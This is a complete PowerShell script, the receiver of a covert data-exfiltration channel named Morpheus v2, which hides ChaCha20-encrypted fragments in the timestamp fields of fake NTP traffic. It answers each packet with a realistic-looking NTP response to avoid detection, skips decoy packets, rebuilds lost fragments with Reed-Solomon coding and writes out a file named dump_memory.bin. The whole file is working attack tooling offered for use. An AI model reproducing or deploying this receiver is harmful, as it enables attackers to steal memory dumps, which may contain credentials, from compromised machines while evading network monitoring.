<#
Morpheus v2 — NTP covert channel receiver (PowerShell 7+)
Aligned with morpheus.c v2 protocol.
Usage: pwsh ./server.ps1 -Key <64-hex-chars> [-Port 123] [-Output dump_memory.bin] [-Timeout 432000]
#>

param(
    [Parameter(Mandatory=$true)][string]$Key,
    [string]$Host = "0.0.0.0",
    [int]$Port = 123,
    [string]$Output = "dump_memory.bin",
    [int]$Timeout = 432000
)

$BLOCK_K = 16
$BLOCK_M = 5
$FRAGMENT_DATA_SIZE = 12
$FEEDBACK_PORT = 124

function Write-Log { param([string]$Level, [string]$Msg)
    Write-Host "$(Get-Date -Format o) [$Level] $Msg"
}

# --- ChaCha20 ---

function Invoke-Rotl32([uint32]$v, [int]$n) {
    return (($v -shl $n) -bor ($v -shr (32 - $n))) -band 0xFFFFFFFF
}

function Invoke-ChaCha20Block([uint32[]]$state) {
    $s = [uint32[]]::new(16)
    [Array]::Copy($state, $s, 16)
    for ($r = 0; $r -lt 10; $r++) {
        # column rounds
        foreach ($qr in @(@(0,4,8,12),@(1,5,9,13),@(2,6,10,14),@(3,7,11,15),
                          @(0,5,10,15),@(1,6,11,12),@(2,7,8,13),@(3,4,9,14))) {
            $a=$qr[0]; $b=$qr[1]; $c=$qr[2]; $d=$qr[3]
            $s[$a] = ($s[$a] + $s[$b]) -band 0xFFFFFFFF; $s[$d] = $s[$d] -bxor $s[$a]; $s[$d] = Invoke-Rotl32 $s[$d] 16
            $s[$c] = ($s[$c] + $s[$d]) -band 0xFFFFFFFF; $s[$b] = $s[$b] -bxor $s[$c]; $s[$b] = Invoke-Rotl32 $s[$b] 12
            $s[$a] = ($s[$a] + $s[$b]) -band 0xFFFFFFFF; $s[$d] = $s[$d] -bxor $s[$a]; $s[$d] = Invoke-Rotl32 $s[$d] 8
            $s[$c] = ($s[$c] + $s[$d]) -band 0xFFFFFFFF; $s[$b] = $s[$b] -bxor $s[$c]; $s[$b] = Invoke-Rotl32 $s[$b] 7
        }
    }
    $out = [uint32[]]::new(16)
    for ($i = 0; $i -lt 16; $i++) { $out[$i] = ($s[$i] + $state[$i]) -band 0xFFFFFFFF }
    return $out
}

function Invoke-ChaCha20Decrypt([byte[]]$keyBytes, [byte[]]$nonce, [byte[]]$data) {
    $state = [uint32[]]::new(16)
    $state[0] = 0x61707865; $state[1] = 0x3320646e; $state[2] = 0x79622d32; $state[3] = 0x6b206574
    for ($i = 0; $i -lt 8; $i++) {
        $state[4+$i] = [BitConverter]::ToUInt32($keyBytes, $i*4)
    }
    $state[12] = 0
    for ($i = 0; $i -lt 3; $i++) {
        $state[13+$i] = [BitConverter]::ToUInt32($nonce, $i*4)
    }

    $result = [byte[]]::new($data.Length)
    $off = 0
    while ($off -lt $data.Length) {
        $ks = Invoke-ChaCha20Block $state
        $state[12] = ($state[12] + 1) -band 0xFFFFFFFF
        $ksBytes = [byte[]]::new(64)
        for ($i = 0; $i -lt 16; $i++) {
            [Array]::Copy([BitConverter]::GetBytes($ks[$i]), 0, $ksBytes, $i*4, 4)
        }
        $chunk = [Math]::Min(64, $data.Length - $off)
        for ($i = 0; $i -lt $chunk; $i++) {
            $result[$off + $i] = $data[$off + $i] -bxor $ksBytes[$i]
        }
        $off += $chunk
    }
    return $result
}

function ConvertTo-Nonce([uint32]$seq) {
    $n = [byte[]]::new(12)
    $seqBytes = [BitConverter]::GetBytes($seq)
    # big-endian seq in last 4 bytes, but nonce is read as little-endian uint32s
    # match the C code: nonce[8..11] = seq big-endian
    $n[8] = ($seq -shr 24) -band 0xFF
    $n[9] = ($seq -shr 16) -band 0xFF
    $n[10] = ($seq -shr 8) -band 0xFF
    $n[11] = $seq -band 0xFF
    return $n
}

# --- GF(256) ---
$GF_EXP = [int[]]::new(512)
$GF_LOG = [int[]]::new(256)

function Initialize-GF {
    $x = 1
    for ($i = 0; $i -lt 255; $i++) {
        $GF_EXP[$i] = $x
        $GF_LOG[$x] = $i
        $x = ($x -shl 1) -bxor $(if ($x -band 0x80) { 0x1d } else { 0 })
        $x = $x -band 0xFF
    }
    for ($i = 255; $i -lt 512; $i++) { $GF_EXP[$i] = $GF_EXP[$i - 255] }
}

function Invoke-GFMul([int]$a, [int]$b) {
    if ($a -eq 0 -or $b -eq 0) { return 0 }
    return $GF_EXP[($GF_LOG[$a] + $GF_LOG[$b]) % 255]
}

function Invoke-GFInv([int]$a) {
    if ($a -eq 0) { throw "GF inv of 0" }
    return $GF_EXP[255 - $GF_LOG[$a]]
}

# --- RS decoder ---

function Invoke-RSSolve([System.Collections.ArrayList]$equations, [int]$k) {
    $n = $equations.Count
    $A = [System.Collections.ArrayList]::new()
    foreach ($eq in $equations) {
        $row = [int[]]::new($k + 1)
        for ($j = 0; $j -lt $k; $j++) { $row[$j] = $eq.Row[$j] }
        $row[$k] = $eq.Y
        [void]$A.Add($row)
    }
    for ($col = 0; $col -lt $k; $col++) {
        $pivotRow = -1
        for ($r = $col; $r -lt $n; $r++) {
            if ($A[$r][$col] -ne 0) { $pivotRow = $r; break }
        }
        if ($pivotRow -eq -1) { throw "Singular RS system" }
        $tmp = $A[$col]; $A[$col] = $A[$pivotRow]; $A[$pivotRow] = $tmp
        $inv = Invoke-GFInv $A[$col][$col]
        for ($j = $col; $j -le $k; $j++) { $A[$col][$j] = Invoke-GFMul $A[$col][$j] $inv }
        for ($r = 0; $r -lt $n; $r++) {
            if ($r -ne $col -and $A[$r][$col] -ne 0) {
                $f = $A[$r][$col]
                for ($j = $col; $j -le $k; $j++) {
                    $A[$r][$j] = $A[$r][$j] -bxor (Invoke-GFMul $f $A[$col][$j])
                }
            }
        }
    }
    $sol = [int[]]::new($k)
    for ($i = 0; $i -lt $k; $i++) { $sol[$i] = $A[$i][$k] }
    return $sol
}

function Invoke-RSDecodeBlock([hashtable]$blockData, [hashtable]$fecData, [int]$kBlock) {
    $missing = @()
    for ($i = 0; $i -lt $kBlock; $i++) {
        if (-not $blockData.ContainsKey($i)) { $missing += $i }
    }
    if ($missing.Count -eq 0) { return @{} }

    $recovered = @{}
    foreach ($m in $missing) { $recovered[$m] = [byte[]]::new($FRAGMENT_DATA_SIZE) }

    for ($b = 0; $b -lt $FRAGMENT_DATA_SIZE; $b++) {
        $eqs = [System.Collections.ArrayList]::new()
        for ($i = 0; $i -lt $kBlock; $i++) {
            if ($blockData.ContainsKey($i)) {
                $row = [int[]]::new($kBlock); $row[$i] = 1
                [void]$eqs.Add(@{ Row = $row; Y = [int]$blockData[$i][$b] })
            }
        }
        foreach ($j in $fecData.Keys) {
            $row = [int[]]::new($kBlock)
            for ($i = 0; $i -lt $kBlock; $i++) {
                $row[$i] = $GF_EXP[($i * ([int]$j + 1)) % 255]
            }
            [void]$eqs.Add(@{ Row = $row; Y = [int]$fecData[$j][$b] })
        }
        if ($eqs.Count -lt $kBlock) { throw "Not enough equations for byte $b" }
        $sol = Invoke-RSSolve ([System.Collections.ArrayList]$eqs[0..($kBlock-1)]) $kBlock
        foreach ($m in $missing) { $recovered[$m][$b] = [byte]$sol[$m] }
    }
    return $recovered
}

# --- Zlib decompression ---
function Invoke-ZlibDecompress([byte[]]$data) {
    $ms = [System.IO.MemoryStream]::new($data)
    try { $zs = [System.IO.Compression.ZLibStream]::new($ms, [System.IO.Compression.CompressionMode]::Decompress) }
    catch { $ms.Position = 0; $zs = [System.IO.Compression.DeflateStream]::new($ms, [System.IO.Compression.CompressionMode]::Decompress) }
    $outStream = [System.IO.MemoryStream]::new()
    $buf = [byte[]]::new(65536)
    while (($read = $zs.Read($buf, 0, $buf.Length)) -gt 0) { $outStream.Write($buf, 0, $read) }
    $zs.Close(); $ms.Close()
    return $outStream.ToArray()
}

# --- Main receiver ---
Initialize-GF

$keyBytes = [byte[]]::new(32)
for ($i = 0; $i -lt 32; $i++) {
    $keyBytes[$i] = [Convert]::ToByte($Key.Substring($i*2, 2), 16)
}

# derive seq obfuscation mask from key (matches C: ChaCha20(key, nonce=0xFF*12, zeros))
$maskNonce = [byte[]](@(0xFF) * 12)
$maskBuf = Invoke-ChaCha20Decrypt $keyBytes $maskNonce ([byte[]]::new(4))
$seqMask = ([uint32]$maskBuf[0] -shl 24) -bor ([uint32]$maskBuf[1] -shl 16) -bor ([uint32]$maskBuf[2] -shl 8) -bor [uint32]$maskBuf[3]
Write-Log "INFO" "Seq mask derived."

$udpClient = [System.Net.Sockets.UdpClient]::new($Port)
$udpClient.Client.ReceiveTimeout = 5000
$udpClient.Client.ReceiveBufferSize = 1 -shl 20
Write-Log "INFO" "Listening on ${Host}:${Port}"

$headerReceived = $false
$totalFragments = 0; $totalSize = 0
$dataPackets = @{}
$fecPackets = @{}
$startTime = Get-Date
$senderAddr = $null

while ($true) {
    try {
        $remoteEP = [System.Net.IPEndPoint]::new([System.Net.IPAddress]::Any, 0)
        $pktData = $udpClient.Receive([ref]$remoteEP)
    } catch {
        if ((New-TimeSpan -Start $startTime).TotalSeconds -gt $Timeout) {
            Write-Log "WARNING" "Timeout."; break
        }
        continue
    }
    if (-not $senderAddr) { $senderAddr = $remoteEP }
    if ($pktData.Length -lt 48) { continue }

    # KoD check: stratum 0 + DENY/RSTR/RATE → skip
    if ($pktData[1] -eq 0) {
        $refId = [System.Text.Encoding]::ASCII.GetString($pktData[12..15])
        if ($refId -in @('DENY','RSTR','RATE')) { continue }
    }

    # send NTPv4 server response with realistic RTT jitter
    Start-Sleep -Milliseconds (Get-Random -Minimum 1 -Maximum 35)
    try {
        $resp = [byte[]]::new(48)
        $clientVN = ($pktData[0] -shr 3) -band 0x07
        if ($clientVN -lt 3) { $clientVN = 4 }
        $resp[0] = (0 -shl 6) -bor ($clientVN -shl 3) -bor 4
        $resp[1] = 2  # stratum 2
        $resp[2] = $pktData[2]  # echo poll
        $resp[3] = 0xEC  # precision -20

        # root delay/dispersion with drift
        if (-not $script:rootDelay) { $script:rootDelay = 0x0010; $script:rootDisp = 0x0020 }
        $script:rootDelay += (Get-Random -Minimum -1 -Maximum 2)
        $script:rootDelay = [Math]::Max(0x0008, [Math]::Min(0x0040, $script:rootDelay))
        $script:rootDisp += (Get-Random -Minimum 0 -Maximum 2)
        if ($script:rootDisp -gt 0x0100) { $script:rootDisp = 0x0020 }
        $rdBytes = [byte[]]@(($script:rootDelay -shr 24) -band 0xFF, ($script:rootDelay -shr 16) -band 0xFF, ($script:rootDelay -shr 8) -band 0xFF, $script:rootDelay -band 0xFF)
        [Array]::Copy($rdBytes, 0, $resp, 4, 4)
        $dispBytes = [byte[]]@(($script:rootDisp -shr 24) -band 0xFF, ($script:rootDisp -shr 16) -band 0xFF, ($script:rootDisp -shr 8) -band 0xFF, $script:rootDisp -band 0xFF)
        [Array]::Copy($dispBytes, 0, $resp, 8, 4)

        # reference ID: MD5(host)[:4]
        $md5 = [System.Security.Cryptography.MD5]::Create()
        $refIdBytes = $md5.ComputeHash([System.Text.Encoding]::UTF8.GetBytes($Host))
        [Array]::Copy($refIdBytes, 0, $resp, 12, 4)

        $ntpNow = [uint32]([DateTimeOffset]::UtcNow.ToUnixTimeSeconds() + 2208988800)
        $nowBytes = [byte[]]@(($ntpNow -shr 24) -band 0xFF, ($ntpNow -shr 16) -band 0xFF, ($ntpNow -shr 8) -band 0xFF, $ntpNow -band 0xFF)
        [Array]::Copy($nowBytes, 0, $resp, 16, 4)  # Ref TS
        $resp[20] = [byte](Get-Random -Maximum 256)  # Ref frac (random)
        [Array]::Copy($pktData, 40, $resp, 24, 8)   # Orig TS = client's Xmit
        [Array]::Copy($nowBytes, 0, $resp, 32, 4)  # Recv TS
        $resp[36] = [byte](Get-Random -Maximum 256)
        [Array]::Copy($nowBytes, 0, $resp, 40, 4)  # Xmit TS
        $resp[44] = [byte](Get-Random -Maximum 256)
        [void]$udpClient.Send($resp, 48, $remoteEP)
    } catch {}

    # extract 16-byte payload from the 4 fraction fields
    $payload = [byte[]]($pktData[20..23] + $pktData[28..31] + $pktData[36..39] + $pktData[44..47])
    $seqMasked = ([uint32]$payload[0] -shl 24) -bor ([uint32]$payload[1] -shl 16) -bor ([uint32]$payload[2] -shl 8) -bor [uint32]$payload[3]
    $seqRaw = $seqMasked -bxor $seqMask

    # header
    if ($seqRaw -eq 0xFFFFFFFF) {
        if (-not $headerReceived) {
            $hdrNonce = ConvertTo-Nonce 0xFFFFFFFF
            $hdrDec = Invoke-ChaCha20Decrypt $keyBytes $hdrNonce ([byte[]]$payload[4..15])
            $totalFragments = ([uint32]$hdrDec[0] -shl 24) -bor ([uint32]$hdrDec[1] -shl 16) -bor ([uint32]$hdrDec[2] -shl 8) -bor [uint32]$hdrDec[3]
            $totalSize = ([uint32]$hdrDec[4] -shl 24) -bor ([uint32]$hdrDec[5] -shl 16) -bor ([uint32]$hdrDec[6] -shl 8) -bor [uint32]$hdrDec[7]
            $headerReceived = $true
            Write-Log "INFO" "Header: $totalFragments fragments, $totalSize bytes."
        }
        continue
    }
    if (-not $headerReceived) { continue }

    $encrypted = [byte[]]$payload[4..15]

    # FEC
    if ($seqRaw -band 0x80000000) {
        $fecIdx = $seqRaw -band 0x7FFFFFFF
        $blockIdx = [Math]::Floor($fecIdx / $BLOCK_M)
        $parityIdx = $fecIdx % $BLOCK_M
        $nonce = ConvertTo-Nonce $seqRaw
        $dec = Invoke-ChaCha20Decrypt $keyBytes $nonce $encrypted
        $fecPackets["${blockIdx}_${parityIdx}"] = $dec
        continue
    }

    # data (decoys produce out-of-range seq → silently skipped)
    $seq = $seqRaw
    if ($seq -ge $totalFragments) { continue }
    $nonce = ConvertTo-Nonce $seq
    $dec = Invoke-ChaCha20Decrypt $keyBytes $nonce $encrypted
    $dataPackets[$seq] = $dec

    if ($dataPackets.Count % 1000 -eq 0 -or $dataPackets.Count -eq $totalFragments) {
        $pct = [Math]::Round($dataPackets.Count / $totalFragments * 100, 1)
        Write-Log "INFO" "Progress: $($dataPackets.Count)/$totalFragments ($pct%)"
    }
    if ($dataPackets.Count -eq $totalFragments) {
        Write-Log "INFO" "All data received."; break
    }
}
$udpClient.Close()
Write-Log "INFO" "Received $($dataPackets.Count)/$totalFragments data, $($fecPackets.Count) FEC."

# RS recovery
$numBlocks = [Math]::Ceiling($totalFragments / $BLOCK_K)
for ($bl = 0; $bl -lt $numBlocks; $bl++) {
    $bStart = $bl * $BLOCK_K
    $kBlock = [Math]::Min($BLOCK_K, $totalFragments - $bStart)
    $bd = @{}
    for ($i = 0; $i -lt $kBlock; $i++) {
        $s = $bStart + $i
        if ($dataPackets.ContainsKey($s)) { $bd[$i] = $dataPackets[$s] }
    }
    if ($bd.Count -eq $kBlock) { continue }
    $fd = @{}
    for ($j = 0; $j -lt $BLOCK_M; $j++) {
        $fk = "${bl}_${j}"
        if ($fecPackets.ContainsKey($fk)) { $fd[$j] = $fecPackets[$fk] }
    }
    try {
        $rec = Invoke-RSDecodeBlock $bd $fd $kBlock
        foreach ($i in $rec.Keys) {
            $dataPackets[$bStart + $i] = $rec[$i]
            Write-Log "INFO" "Recovered fragment $($bStart + $i) via RS."
        }
    } catch {
        Write-Log "ERROR" "RS block $bl failed: $_"
    }
}

# reassemble
$reconstructed = [byte[]]::new($totalFragments * $FRAGMENT_DATA_SIZE)
for ($s = 0; $s -lt $totalFragments; $s++) {
    $frag = if ($dataPackets.ContainsKey($s)) { $dataPackets[$s] } else { [byte[]]::new($FRAGMENT_DATA_SIZE) }
    [Array]::Copy($frag, 0, $reconstructed, $s * $FRAGMENT_DATA_SIZE, [Math]::Min($frag.Length, $FRAGMENT_DATA_SIZE))
}
$reconstructed = $reconstructed[0..($totalSize - 1)]

try {
    $dump = Invoke-ZlibDecompress $reconstructed
    [System.IO.File]::WriteAllBytes($Output, $dump)
    Write-Log "INFO" "Dump written: $Output ($($dump.Length) bytes)"
} catch {
    Write-Log "ERROR" "Decompression failed: $_"
    $cf = "$Output.compressed"
    [System.IO.File]::WriteAllBytes($cf, $reconstructed)
    Write-Log "INFO" "Compressed saved: $cf"
}

# feedback
$missingList = [System.Collections.Generic.List[int]]::new()
for ($i = 0; $i -lt $totalFragments; $i++) {
    if (-not $dataPackets.ContainsKey($i)) { $missingList.Add($i) }
}
if ($senderAddr) {
    $fb = [System.Collections.Generic.List[byte]]::new()
    $countBytes = [byte[]]@(
        ($missingList.Count -shr 24) -band 0xFF,
        ($missingList.Count -shr 16) -band 0xFF,
        ($missingList.Count -shr 8) -band 0xFF,
        $missingList.Count -band 0xFF
    )
    $fb.AddRange($countBytes)
    foreach ($s in $missingList) {
        $fb.AddRange([byte[]]@(($s -shr 24) -band 0xFF, ($s -shr 16) -band 0xFF, ($s -shr 8) -band 0xFF, $s -band 0xFF))
    }
    $fbClient = [System.Net.Sockets.UdpClient]::new()
    try {
        [void]$fbClient.Send($fb.ToArray(), $fb.Count, $senderAddr.Address.ToString(), $FEEDBACK_PORT)
        Write-Log "INFO" "Feedback sent to $($senderAddr.Address):$FEEDBACK_PORT ($($missingList.Count) missing)"
    } catch { Write-Log "ERROR" "Feedback failed: $_" }
    finally { $fbClient.Close() }
}
